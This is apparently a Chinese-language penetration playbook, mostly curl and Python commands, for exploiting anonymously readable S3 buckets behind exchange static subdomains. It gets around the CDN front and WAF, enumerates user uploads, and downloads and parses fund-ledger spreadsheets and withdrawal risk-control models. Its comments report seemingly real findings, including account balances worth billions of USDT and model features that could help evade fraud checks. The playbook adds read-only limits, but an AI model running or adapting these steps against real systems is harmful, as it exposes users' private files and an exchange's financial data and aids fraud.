# S3 桶匿名 ListBucket + GetObject（static 子域前置 → 存储层直连）
# 适用：交易所/业务站的 static.<domain> 指向 S3（或 CF 前置的 S3）。
# 全部为只读 GET，禁止 PUT/DELETE，禁止批量下载用户数据。

B=http://static.<domain>          # 或 https
SRC=https://<bucket>.s3.<region>.amazonaws.com

# ---------- 0. 前置：换掉会被拦的 UA ----------
UA='curl/7.81.0'                  # python-urllib / 空 UA 常被 CF 前置 403

# ---------- 1. 顶层：拿桶名 + 前缀地图 ----------
curl -s -A "$UA" "$B/?list-type=2&delimiter=%2F&max-keys=1000"
# 判据：HTTP 200 且 body 含 <ListBucketResult><Name>BUCKET</Name><KeyCount>N</KeyCount>
#        + <CommonPrefixes><Prefix>xxx/</Prefix>...
# 注意：若只回 SPA 首页 HTML（无 ListBucketResult）→ 只是静态回落，不是真列举。

# ---------- 2. 直连区域端点，确认暴露在存储层（绕开前置） ----------
curl -s -A "$UA" "$SRC/?list-type=2&max-keys=3"
# 200 + ListBucketResult ⇒ 匿名 ListBucket 成立
# 301 PermanentRedirect ⇒ region 不对，读 <Endpoint> 换 region 重试
# 403 AccessDenied ⇒ 只禁 ListBucket，转第 4 步单键探测

# ---------- 3. 枚举用户上传/业务导出前缀 ----------
for p in '1%2Fuser%2Fcommon%2F' 'excel%2F' 'pdf%2F' 'app%2F'; do
  echo "== $p"; curl -s -A "$UA" "$B/?list-type=2&prefix=$p&max-keys=1000" | grep -oE '<Key>[^<]+' | sed 's/<Key>//' | head
done
# <IsTruncated>true</IsTruncated> 时继续：
#   &continuation-token=<NextContinuationToken>（做 URL 编码）

# ---------- 4. 单对象匿名读取（先 Range 取证 64 字节，不要整包拉） ----------
curl -s -A "$UA" -r 0-63 -D - -o /dev/null \
  "$B/1/user/common/<uuid>-<ts>.jpg"
# 判据：206 / Content-Type: image/jpeg / Content-Length: 原始尺寸
#       二进制头为 JPEG/PNG 魔数 ⇒ 原始用户文件可匿名下载

# ---------- 5. 取证落盘（仅元数据与少量样本） ----------
curl -s -A "$UA" "$B/?list-type=2&prefix=excel%2F&max-keys=1000" -o list_excel.xml
grep -c '<Key>' list_excel.xml

# ---------- 结论口径 ----------
# ListBucket 200 + GetObject 206  ⇒ 匿名可列举且可下载（本条）
# ListBucket 403 + GetObject 404/200 ⇒ 仅对象级匿名可读，需知道键名
# ListBucket 200 但只有 SPA 首页 ⇒ 假阳性
# 与 WAF 的关系：登记子域（kyc.*）被地域/ASN 规则挡死时，
#   同一批用户文件常在同一存储桶的另一个未受保护子域（static.*）下可读 —— 必查。

# ================= 6. 资金运营台账（prefix=excel/） =================
# 前提：第 1/2 步已完成，匿名 List+Get 成立。
curl -s -A "$UA" "$B/?list-type=2&prefix=excel%2F&max-keys=1000" -o list_excel.xml
grep -oE '<Key>[^<]+' list_excel.xml | sed 's/<Key>//'
# 观察口径（实测样本 44 键，9.4–15.9KB，44/44 HEAD 200）：
#   maker_userFund*.xlsx        做市账户余额（样本 89 行 / 88 条 usdt，2,000,000–20,000,000/户，合计 1,110,000,000）
#   maker_userFund(12)-*.xlsx   同族大盘（样本 72 行，合计 4,016,120,400）
#   spot_userFund*.xlsx         现货账户余额
#   量化账户充值*.xlsx          量化账户充值明细（样本 49×2,000,000=98,000,000 USDT）
#   节点退款*.xlsx              节点退款名单（样本 285 行，112 条 usdt 合计 101,250.16，备注「节点退款<uid>」）
#   模版_*划转账户base.xlsx     内部划转账户（样本 22 条，USDT 合计 33,000,000）

# 单表静态解析（不执行、不宏、不上传）：
python3 - <<'PY'
import zipfile, re
f = "maker_userFund-<ts>.xlsx"
z = zipfile.ZipFile(f)
print(z.namelist())
ss = z.read("xl/sharedStrings.xml").decode("utf-8", "ignore")
print(re.findall(r"<t[^>]*>([^<]*)</t>", ss)[:50])   # 列名/备注
print(z.read("xl/worksheets/sheet1.xml")[:2000])      # 行与数值
PY
# 判据：能列出「用户ID / 币种 / 数量」并算出分币种合计 ⇒ 资金台账泄露成立。

# ================= 7. 提现审批风控模型（prefix=machine-learning-model/WITHDRAW/） =================
curl -s -A "$UA" "$B/?list-type=2&prefix=machine-learning-model%2FWITHDRAW%2F&max-keys=1000" -o list_ml.xml
grep -c '<Key>' list_ml.xml     # 实测 719 份，间隔 4h，单份约 260KB，总量约 231.9MB
grep -oE '<Key>[^<]+' list_ml.xml | tail -3

# 取单份做静态指纹（严禁反序列化 / 严禁 ObjectInputStream 加载）：
curl -s -A "$UA" "$B/machine-learning-model/WITHDRAW/WITHDRAW-<ts>.serializable" -o wd.serializable
python3 - <<'PY'
d = open("wd.serializable","rb").read()
print(d[:4].hex())                                # aced0005 = Java 序列化流
import re
strs = re.findall(rb"[ -~]{4,}", d)
for k in (b"smile", b"RandomForest", b"approval_amount", b"GINI", b"CART"):
    print(k, any(k in s for s in strs))
print([s for s in strs if b"approval" in s or b"report_" in s][:20])
PY
# 判据：aced0005 + smile.classification.RandomForest + 特征
#   approval_amount / approval_amountUsd / approval_currencyId / report_00000001..37（实测 17 特征，GINI/CART）
#   ⇒ 提现审批风控模型的输入与决策边界可离线还原。
# 注意：拿到模型不等于能绕过——真绕开需真实账户与提现动作实测，未授权时不要执行资金操作。

# ================= 8. 管理面收尾对照（只读） =================
for q in acl policy location versioning; do
  printf "%s " "$q"; curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "$B/?$q"
done
# 实测均 403 AccessDenied ⇒ 匿名仅 List/Get；不要尝试 PUT 写探测。
